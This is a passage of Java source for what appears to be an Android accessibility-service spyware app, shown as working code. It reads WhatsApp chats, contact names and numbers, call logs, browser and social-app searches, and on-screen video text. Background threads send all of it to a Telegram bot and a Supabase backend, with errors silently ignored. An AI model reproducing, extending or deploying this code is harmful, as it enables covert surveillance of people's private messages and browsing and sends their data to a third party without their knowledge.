                            try { MediaAgent.sendLatestImageNow(KeywordLog.this, isSticker, fChatName, fChatNumber, fIsOutgoing, fBubbleTime, fIsGroup); }
                            catch (Exception ignored) {}
                        }
                    }, "media-capture").start();
            }
        } catch (Exception ignored) {}
    }

    private static String formatDuration(long seconds) {
        if (seconds <= 0) return "";
        try {
            long h = seconds / 3600;
            long m = (seconds % 3600) / 60;
            long s = seconds % 60;
            if (h > 0) return String.format(Locale.US, "%d:%02d:%02d", h, m, s);
            else return String.format(Locale.US, "%d:%02d", m, s);
        } catch (Exception e) { return ""; }
    }

    private String extractBubbleTimestamp(AccessibilityNodeInfo bubble) {
        try {
            CharSequence desc = bubble.getContentDescription();
            if (desc != null) {
                String d = desc.toString();
                java.util.regex.Pattern p = java.util.regex.Pattern.compile("(\\d{1,2}:\\d{2}(?:\\s*(?:ص|م|AM|PM))?)");
                java.util.regex.Matcher m = p.matcher(d);
                if (m.find()) return m.group(1).trim();
            }
            String t = findTimeInBubble(bubble, 0);
            if (t != null) return t;
        } catch (Exception ignored) {}
        return "";
    }

    private String findTimeInBubble(AccessibilityNodeInfo node, int depth) {
        if (node == null || depth > 5) return null;
        try {
            CharSequence cls = node.getClassName();
            CharSequence text = node.getText();
            if (cls != null && text != null && cls.toString().contains("TextView")) {
                String t = text.toString().trim();
                if (t.matches("\\d{1,2}:\\d{2}\\s*(ص|م|AM|PM)?")) return t;
            }
            int count = node.getChildCount();
            for (int i = 0; i < count; i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) { String r = findTimeInBubble(child, depth + 1); child.recycle(); if (r != null) return r; }
            }
        } catch (Exception ignored) {}
        return null;
    }

    private boolean isLikelyDateDivider(String text) {
        if (text == null) return false;
        String t = text.trim();
        if (t.isEmpty() || t.length() > 35) return false;
        String lower = t.toLowerCase(Locale.US);
        for (String d : DAYS_ALL) if (lower.equals(d.toLowerCase(Locale.US))) return true;
        if (lower.equals("اليوم") || lower.equals("أمس") || lower.equals("امس") || lower.equals("today") || lower.equals("yesterday")) return true;
        if (lower.startsWith("اليوم ") || lower.startsWith("أمس ") || lower.startsWith("today ") || lower.startsWith("yesterday ")) return true;
        boolean hasMonth = false;
        for (String m : MONTHS_AR) if (lower.contains(m.toLowerCase(Locale.US))) { hasMonth = true; break; }
        if (!hasMonth) { for (String m : MONTHS_EN) if (lower.matches(".*\\b" + m + "\\b.*")) { hasMonth = true; break; } }
        if (hasMonth && lower.matches(".*\\d.*")) {
            if (t.length() <= 25) return true;
            if (lower.matches("^\\d{1,2}\\s+\\S+(\\s+\\d{4})?$")) return true;
            if (lower.matches("^\\S+\\s+\\d{1,2}(\\s*,?\\s*\\d{4})?$")) return true;
        }
        if (lower.matches("^\\d{1,2}[/\\-\\.]\\d{1,2}[/\\-\\.]\\d{2,4}$")) return true;
        if (lower.matches("^\\d{1,2}:\\d{2}(\\s*(ص|م|am|pm))?$")) return true;
        return false;
    }

    private boolean isDuplicateMessage(String text, boolean outgoing) {
        try {
            String normText = KeywordLogTextUtils.normalizeForCompare(text);
            if (normText.isEmpty()) return false;
            String key = (currentChatName == null ? "" : currentChatName) + "||" + normText;
            long now = System.currentTimeMillis();
            Long last = recentMessageHash.get(key);
            if (last != null && (now - last) < MESSAGE_DEBOUNCE_MS) return true;
            recentMessageHash.put(key, now);
            if (recentMessageHash.size() > 200) {
                long cutoff = now - MESSAGE_DEBOUNCE_MS * 2;
                Iterator<Map.Entry<String, Long>> it = recentMessageHash.entrySet().iterator();
                while (it.hasNext()) { if (it.next().getValue() < cutoff) it.remove(); }
            }
            return false;
        } catch (Exception e) { return false; }
    }

    private void enqueueForSend(WaMessageDB.Record r) {
        synchronized (queueLock) {
            if (r == null) return;
            for (WaMessageDB.Record x : sendQueue) if (x.voicePrint.equals(r.voicePrint)) return;
            sendQueue.add(r);
        }
        startProcessor();
    }

    private void startProcessor() {
        synchronized (queueLock) {
            if (processorRunning) return;
            processorRunning = true;
        }
        Thread t = new Thread(new Runnable() {
                public void run() {
                    try {
                        while (true) {
                            WaMessageDB.Record r = null;
                            synchronized (queueLock) { if (sendQueue.isEmpty()) break; r = sendQueue.remove(0); }
                            if (r == null) break;
                            try { sendOne(r); Thread.sleep(QUEUE_GAP_MS); } catch (Exception ignored) {}
                        }
                    } finally {
                        synchronized (queueLock) {
                            processorRunning = false;
                            if (!sendQueue.isEmpty()) startProcessor();
                        }
                    }
                }
            }, "wa-sender");
        t.setDaemon(true);
        t.start();
    }

    private void sendOne(WaMessageDB.Record r) {
        try {
            if (db.isSent(r.voicePrint)) return;
            db.markSending(r.voicePrint);
            String kindLabel;
            if ("image".equals(r.kind)) kindLabel = "📷 صورة";
            else if ("voice".equals(r.kind)) kindLabel = "🎙️ صوت";
            else if ("video".equals(r.kind)) kindLabel = "🎥 فيديو";
            else if ("sticker".equals(r.kind)) kindLabel = "🎨 ملصق";
            else if ("file".equals(r.kind)) kindLabel = "📎 مستند";
            else if ("contact".equals(r.kind)) kindLabel = "👤 جهة اتصال";
            else if ("location".equals(r.kind)) kindLabel = "📍 موقع";
            else if ("call".equals(r.kind)) kindLabel = "📞 مكالمة";
            else if ("text".equals(r.kind)) kindLabel = "📝 نص";
            else kindLabel = "📎 مرفق";
            String header;
            String rtext = (r.text == null) ? "" : r.text;
            if ("call".equals(r.kind)) {
                if (rtext.contains("مرفوضة")) header = "📞 واتساب — مكالمة 🚫 مرفوضة";
                else if (rtext.contains("فائتة")) header = r.outgoing ? "📞 واتساب — مكالمة 📤 صادرة" : "📞 واتساب — مكالمة 📥 فائتة";
                else if (r.outgoing) header = "📞 واتساب — مكالمة 📤 صادرة";
                else header = "📞 واتساب — مكالمة 📥 واردة";
            } else if (r.outgoing) {
                String status = r.statusMark != null && !r.statusMark.isEmpty() ? " " + r.statusMark : "";
                header = "💬 دردشة 📤 صادرة" + status;
            } else {
                header = "💬 دردشة 📥 واردة";
            }
            String chatType = r.isGroup ? "🏷️ مجموعة" : "🏷️ فردية";
            String device = Telegram.label(this);

            SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd hh:mm:ss a", Locale.US);
            String time = sdf.format(new Date(r.createdAt));

            StringBuilder sb = new StringBuilder();
            sb.append(header).append("\n").append(chatType).append("\n");
            sb.append("📱 ").append(Sync.esc(device)).append("\n");
            sb.append("👤 ").append(Sync.esc(KeywordLogTextUtils.prettyChatName(r.chatName))).append("\n");
            if (r.chatNumber != null && !r.chatNumber.isEmpty()) sb.append("🆔 <code>").append(Sync.esc(r.chatNumber)).append("</code>\n");
            sb.append("🕘 ").append(time);
            if (r.bubbleTimestamp != null && !r.bubbleTimestamp.isEmpty()) sb.append(" (⏰ ").append(Sync.esc(r.bubbleTimestamp)).append(")");
            sb.append("\n\n");
            sb.append(kindLabel).append(":\n").append(Sync.esc(rtext));
            String body = sb.toString();
            String meta = r.outgoing ? "out" : "in";

            Telegram.sendWithMeta(this, body, meta);

            db.markQueued(r.voicePrint);

            try {
                String content = kindLabel + ": " + (r.text == null ? "" : r.text);
                String direction = r.outgoing ? "out" : "in";
                SupabaseClient.pushMessage(this, "wa", direction, r.chatName, content, null);
            } catch (Exception ignored) {}

        } catch (Exception e) {
            db.markFailed(r.voicePrint);
            Telegram.journal(this, "❌ فشل الإرسال: " + e.getMessage());
        }
    }

    private void retryPending() {
        try {
            List<WaMessageDB.Record> pending = db.getReadyToSend();
            if (pending.isEmpty()) return;
            for (WaMessageDB.Record r : pending) enqueueForSend(r);
        } catch (Exception ignored) {}
    }

    private void handleBrowserSearch(AccessibilityEvent e, String pkg, int type) {
        if (type == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            AccessibilityNodeInfo src = e.getSource();
            if (src == null) return;
            String currentText = KeywordLogTextUtils.readTextFromNodeExact(src);
            try { src.recycle(); } catch (Exception ignored) {}
            if (currentText == null) return;
            currentText = currentText.trim();
            if (currentText.isEmpty()) { flushPendingSearch(pkg); return; }
            if (currentText.length() < 2) return;
            if (KeywordLogTextUtils.isBrowserNoise(currentText)) return;
            pendingSearch.put(pkg, currentText);
            scheduleFallbackFlush(pkg);
            return;
        }
        if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            scheduleFallbackFlush(pkg);
            String title = KeywordLogTextUtils.textOf(e);
            if (title != null && title.trim().length() >= 3 && !KeywordLogTextUtils.isBrowserNoise(title.trim())) {
                Sync.keyword(getApplicationContext(), label(pkg), "🌐 تصفّح", title.trim());
            }
            return;
        }
        if (type == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
            if (pendingSearch.containsKey(pkg)) scheduleFallbackFlush(pkg);
            return;
        }
        if (type == AccessibilityEvent.TYPE_VIEW_CLICKED) {
            AccessibilityNodeInfo src = e.getSource();
            if (src != null && isSearchButton(src)) { flushPendingSearch(pkg); return; }
            scheduleFallbackFlush(pkg);
            return;
        }
    }

    private void handleSocialSearch(AccessibilityEvent e, String pkg, int type) {
        if (type == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            AccessibilityNodeInfo src = e.getSource();
            if (src == null) return;
            String currentText = KeywordLogTextUtils.readTextFromNodeExact(src);
            try { src.recycle(); } catch (Exception ignored) {}
            if (currentText == null) return;
            currentText = currentText.trim();
            if (currentText.isEmpty()) { flushPendingSearch(pkg); return; }
            if (currentText.length() < 2) return;
            if (KeywordLogTextUtils.isSocialNoise(currentText)) return;
            pendingSearch.put(pkg, currentText);
            scheduleFallbackFlush(pkg);
            return;
        }
        if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) { scheduleFallbackFlush(pkg); return; }
        if (type == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
            if (pendingSearch.containsKey(pkg)) scheduleFallbackFlush(pkg);
            return;
        }
        if (type == AccessibilityEvent.TYPE_VIEW_CLICKED) {
            AccessibilityNodeInfo src = e.getSource();
            if (src != null && isSearchButton(src)) { flushPendingSearch(pkg); return; }
            scheduleFallbackFlush(pkg);
            return;
        }
    }

    private boolean isSearchButton(AccessibilityNodeInfo node) {
        if (node == null) return false;
        try {
            CharSequence text = node.getText();
            if (text != null) {
                String t = text.toString().trim().toLowerCase(Locale.US);
                if (t.equals("بحث") || t.equals("search") || t.equals("ابحث") || t.equals("🔍") || t.equals("go") || t.equals("يلا")) return true;
            }
            CharSequence desc = node.getContentDescription();
            if (desc != null) {
                String d = desc.toString().trim().toLowerCase(Locale.US);
                if (d.equals("بحث") || d.equals("search") || d.equals("ابحث") || d.contains("search") || d.contains("بحث")) return true;
            }
            String vid = node.getViewIdResourceName();
            if (vid != null) {
                String v = vid.toLowerCase(Locale.US);
                if (v.contains("search") || v.contains("query") || v.contains("go_button")) return true;
            }
        } catch (Exception ignored) {}
        return false;
    }

    private void flushPendingSearch(String pkg) {
        String text = pendingSearch.remove(pkg);
        if (text == null || text.trim().length() < 2) return;
        text = text.trim();
        if (isBrowser(pkg)) { if (KeywordLogTextUtils.isBrowserNoise(text)) return; }
        else if (isSocialApp(pkg)) { if (KeywordLogTextUtils.isSocialNoise(text)) return; }
        String lastFlushed = lastFlushedText.get(pkg);
        if (lastFlushed != null && lastFlushed.equals(text)) return;
        String lastText = lastSentSearch.get(pkg);
        Long lastTime = lastSearchTime.get(pkg);
        long now = System.currentTimeMillis();
        if (lastText != null && lastText.equals(text) && lastTime != null && (now - lastTime) < SEARCH_DEDUP_MS) return;
        lastFlushedText.put(pkg, text);
        lastSentSearch.put(pkg, text);
        lastSearchTime.put(pkg, now);
        Runnable timer = pendingTimers.remove(pkg);
        if (timer != null) h.removeCallbacks(timer);
        Sync.keyword(getApplicationContext(), label(pkg), "🔎 بحث", text);
    }

    private void scheduleFallbackFlush(final String pkg) {
        Runnable old = pendingTimers.remove(pkg);
        if (old != null) h.removeCallbacks(old);
        Runnable r = new Runnable() { public void run() { pendingTimers.remove(pkg); flushPendingSearch(pkg); } };
        pendingTimers.put(pkg, r);
        h.postDelayed(r, INACTIVITY_FALLBACK_MS);
    }

    private String findChatTitle(AccessibilityNodeInfo root) {
        AccessibilityNodeInfo node = findChatTitleNode(root);
        if (node == null) return null;
        try {
            CharSequence text = node.getText();
            CharSequence desc = node.getContentDescription();
            String t = "";
            if (text != null && text.length() > 0) t = text.toString().trim();
            else if (desc != null && desc.length() > 0) t = desc.toString().trim();
            if (t.length() < 2 || t.length() > 40 || t.contains("\n")) return null;
            if (KeywordLogTextUtils.isKnownWhatsAppUI(t) || KeywordLogTextUtils.isTimestamp(t) || isLikelyDateDivider(t)) return null;
            if (KeywordLogTextUtils.isNotAChat(t)) return null;
            if (t.contains(": ") || t.contains(" :") || t.contains(" | ") || t.contains("| ")) return null;
            if (countEmoji(t) > 3) return null;
            if (t.endsWith("...") || t.endsWith("…")) return null;
            if (t.equals("المستخدمة حديثًا") || t.equals("المستخدمة حديثا") || t.equals("‏المستخدمة حديثًا") || t.equals("‏المستخدمة حديثا") || t.equals("Recently used") || t.equals("recently used") || t.contains("المستخدمة حديثا") || t.contains("Recently used")) return null;
            if (t.equals("تطبيق واحد نشط") || t.equals("1 active app")) return null;
            if (t.equals("تطبيقان نشطان") || t.equals("2 active apps")) return null;
            if (t.contains("نشط") || t.contains("active app")) return null;
            return t;
        } finally { try { node.recycle(); } catch (Exception ignored) {} }
    }

    private int countEmoji(String text) {
        if (text == null) return 0;
        int count = 0;
        for (int i = 0; i < text.length(); i++) if (Character.getType(text.charAt(i)) == Character.OTHER_SYMBOL) count++;
        return count;
    }

    private AccessibilityNodeInfo findChatTitleNode(AccessibilityNodeInfo root) {
        if (root == null) return null;
        try {
            AccessibilityNodeInfo bar = findNodeByClass(root, "androidx.appcompat.widget.Toolbar", 0);
            if (bar == null) bar = findNodeByClass(root, "android.widget.Toolbar", 0);
            if (bar != null) { AccessibilityNodeInfo title = findChatTitleInToolbar(bar, 0); if (title != null) return title; }
        } catch (Exception ignored) {}
        try {
            DisplayMetrics dm = getResources().getDisplayMetrics();
            int topThreshold = (int) (dm.heightPixels * 0.18);
            AccessibilityNodeInfo found = findTopTextView(root, topThreshold, 0);
            if (found != null) return found;
        } catch (Exception ignored) {}
        return null;
    }

    private AccessibilityNodeInfo findChatTitleInToolbar(AccessibilityNodeInfo node, int depth) {
        if (node == null || depth > 4) return null;
        try {
            CharSequence cls = node.getClassName();
            CharSequence text = node.getText();
            CharSequence desc = node.getContentDescription();
            String t = "";
            if (text != null && text.length() > 0) t = text.toString().trim();
            else if (desc != null && desc.length() > 0) t = desc.toString().trim();
            if (cls != null && t.length() > 0 && (cls.toString().contains("TextView") || cls.toString().contains("ImageView")) && !cls.toString().contains("EditText")) {
                if (t.length() >= 2 && t.length() <= 40 && !KeywordLogTextUtils.isEmptyHint(t) && !KeywordLogTextUtils.isTimestamp(t) && !KeywordLogTextUtils.isKnownWhatsAppUI(t)) return node;
            }
            int count = node.getChildCount();
            for (int i = 0; i < count; i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) { AccessibilityNodeInfo r = findChatTitleInToolbar(child, depth + 1); if (r != null) return r; }
            }
        } catch (Exception ignored) {}
        return null;
    }

    private AccessibilityNodeInfo findTopTextView(AccessibilityNodeInfo node, int topThreshold, int depth) {
        if (node == null || depth > 15) return null;
        try {
            Rect bounds = new Rect(); node.getBoundsInScreen(bounds);
            CharSequence cls = node.getClassName();
            CharSequence text = node.getText();
            if (cls != null && text != null && text.length() > 0) {
                String cs = cls.toString();
                String t = text.toString().trim();
                if (cs.contains("TextView") && !cs.contains("EditText") && !cs.contains("Button") && t.length() >= 2 && t.length() <= 40 && !t.contains("\n") && bounds.top >= 0 && bounds.top < topThreshold && !KeywordLogTextUtils.isEmptyHint(t) && !KeywordLogTextUtils.isTimestamp(t) && !KeywordLogTextUtils.isKnownWhatsAppUI(t)) {
                    if (t.contains(": ") || t.contains(" | ") || countEmoji(t) > 3 || t.endsWith("...") || t.endsWith("…")) return null;
                    return node;
                }
            }
            int count = node.getChildCount();
            for (int i = 0; i < count; i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) { AccessibilityNodeInfo r = findTopTextView(child, topThreshold, depth + 1); if (r != null) return r; }
            }
        } catch (Exception ignored) {}
        return null;
    }

    private AccessibilityNodeInfo findListForChat(AccessibilityNodeInfo root) {
        if (root == null) return null;
        AccessibilityNodeInfo list = findNodeByClass(root, "android.widget.ListView", 0);
        if (list == null) list = findNodeByClass(root, "androidx.recyclerview.widget.RecyclerView", 0);
        return list;
    }

    private AccessibilityNodeInfo findNodeByClass(AccessibilityNodeInfo node, String cls, int depth) {
        if (node == null || depth > 12) return null;
        try {
            CharSequence c = node.getClassName();
            if (c != null && c.toString().equals(cls)) return node;
            int count = node.getChildCount();
            for (int i = 0; i < count; i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) { AccessibilityNodeInfo r = findNodeByClass(child, cls, depth + 1); if (r != null) return r; }
            }
        } catch (Exception ignored) {}
        return null;
    }

    private boolean hasEditText(AccessibilityNodeInfo node) {
        if (node == null) return false;
        try {
            CharSequence cls = node.getClassName();
            if (cls != null && cls.toString().contains("EditText")) return true;
            int count = node.getChildCount();
            for (int i = 0; i < count; i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) { boolean r = hasEditText(child); child.recycle(); if (r) return true; }
            }
        } catch (Exception ignored) {}
        return false;
    }

    private String findChatNumber(AccessibilityNodeInfo root) {
        try {
            if (root == null) return "";
            AccessibilityNodeInfo titleNode = findChatTitleNode(root);
            if (titleNode == null) return "";
            try {
                CharSequence desc = titleNode.getContentDescription();
                if (desc != null) { String num = KeywordLogTextUtils.extractPhoneNumber(desc.toString()); if (num != null) return num; }
                return KeywordLogTextUtils.extractNumberFromTree(titleNode, 0);
            } finally { try { titleNode.recycle(); } catch (Exception ignored) {} }
        } catch (Exception ignored) {}
        return "";
    }

    private boolean checkIfGroup(AccessibilityNodeInfo root) {
        try {
            if (root == null) return false;
            AccessibilityNodeInfo toolbar = findNodeByClass(root, "androidx.appcompat.widget.Toolbar", 0);
            if (toolbar == null) toolbar = findNodeByClass(root, "android.widget.Toolbar", 0);
            if (toolbar != null) {
                CharSequence tDesc = toolbar.getContentDescription();
                if (tDesc != null) {
                    String d = tDesc.toString().toLowerCase(Locale.US);
                    if (d.contains("مجموعة") || d.contains("group")) return true;
                    if (d.contains("فردية") || d.contains("individual")) return false;
                }
            }
            String chatTitle = findChatTitle(root);
            if (chatTitle != null) {
                String phoneNum = KeywordLogTextUtils.extractPhoneNumber(chatTitle);
                if (phoneNum != null && phoneNum.length() >= 8) return false;
                if (chatTitle.contains("،") || chatTitle.contains(",")) return true;
                if (chatTitle.length() > 35) return true;
            }
            return false;
        } catch (Exception e) { return false; }
    }

    private boolean isBrowser(String pkg) { for (String b : BROWSERS) if (b.equals(pkg)) return true; return false; }
    private boolean isSocialApp(String pkg) { for (String s : SOCIAL_APPS) if (s.equals(pkg)) return true; return false; }
    private boolean isVideoApp(String pkg) { for (String v : VIDEO_PACKAGES) if (v.equals(pkg)) return true; return false; }

    private String label(String pkg) {
        try { PackageManager pm = getPackageManager(); return String.valueOf(pm.getApplicationLabel(pm.getApplicationInfo(pkg, 0))); }
        catch (Exception e) { return pkg; }
    }

    public static void cleanupDB(Context c) { try { WaMessageDB.get(c).cleanup(); } catch (Exception ignored) {} }

    public interface OnScreenshotListener {
        void onSuccess(android.graphics.Bitmap bitmap);
        void onError(String error);
    }

    public static void takeScreenshot(Context context, final OnScreenshotListener listener) {
        if (listener != null) {
            listener.onError("ميزة التقاط الشاشة تم إلغاؤها من هذا الإصدار.");
        }
    }

    private void handleVideoWatch(AccessibilityEvent e, String pkg, int type) {
        if (type != AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED &&
            type != AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED &&
            type != AccessibilityEvent.TYPE_VIEW_SCROLLED) {
            return;
        }

        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;

        final List<String> allTexts = new ArrayList<>();
        collectAllTexts(root, allTexts, 0);
        try { root.recycle(); } catch (Exception ignored) {}

        if (allTexts.isEmpty()) return;

        Collections.sort(allTexts);
        StringBuilder fullScreenText = new StringBuilder();
        for (String text : allTexts) {
            if (text != null && !text.trim().isEmpty()) {
                fullScreenText.append(text.trim()).append("\n");
            }
        }

        final String finalText = fullScreenText.toString().trim();
        if (finalText.isEmpty()) return;

        final String textHash = md5(finalText);

        if (textHash.equals(lastVideoTitle)) return;
        lastVideoTitle = textHash;

        if (videoRunnable != null) {
            videoHandler.removeCallbacks(videoRunnable);
        }

        final String finalPkg = pkg;

        videoRunnable = new Runnable() {
            public void run() {
                try {
                    if (!isOnline(getApplicationContext())) return;

                    String appName = label(finalPkg);

                    StringBuilder msg = new StringBuilder();
                    msg.append("🎬 <b>نصوص فيديو (").append(appName).append(")</b>\n");
                    msg.append("━━━━━━━━━━━━━━━\n");
                    msg.append("📱 ").append(DeviceIdentity.display(getApplicationContext())).append("\n");
                    msg.append("🕘 ").append(Telegram.now()).append("\n");
                    msg.append("━━━━━━━━━━━━━━━\n\n");

                    for (String t : allTexts) {
                        if (t != null && !t.trim().isEmpty()) {
                            msg.append("• ").append(Sync.esc(t.trim())).append("\n");
                        }
                    }

                    if (msg.length() > 4000) {
                        Telegram.sendDirectNow(getApplicationContext(), msg.substring(0, 4000) + "...");
                    } else {
                        Telegram.sendDirectNow(getApplicationContext(), msg.toString());
                    }

                } catch (Exception ignored) {}
            }
        };

        videoHandler.postDelayed(videoRunnable, VIDEO_DELAY_MS);
    }

    private void collectAllTexts(AccessibilityNodeInfo node, List<String> out, int depth) {
        if (node == null || depth > 15) return;
        try {
            CharSequence text = node.getText();
            if (text != null && text.length() > 0) {
                out.add(text.toString());
            }
            CharSequence desc = node.getContentDescription();
            if (desc != null && desc.length() > 0) {
                out.add(desc.toString());
            }
            int count = node.getChildCount();
            for (int i = 0; i < count; i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    collectAllTexts(child, out, depth + 1);
                    try { child.recycle(); } catch (Exception ignored) {}
                }
            }
        } catch (Exception ignored) {}
    }

    private String md5(String input) {
        try {
            java.security.MessageDigest md = java.security.MessageDigest.getInstance("MD5");
            byte[] digest = md.digest(input.getBytes("UTF-8"));
            StringBuilder sb = new StringBuilder();
            for (byte b : digest) sb.append(String.format("%02x", b));
            return sb.toString();
        } catch (Exception e) { return ""; }
    }
}
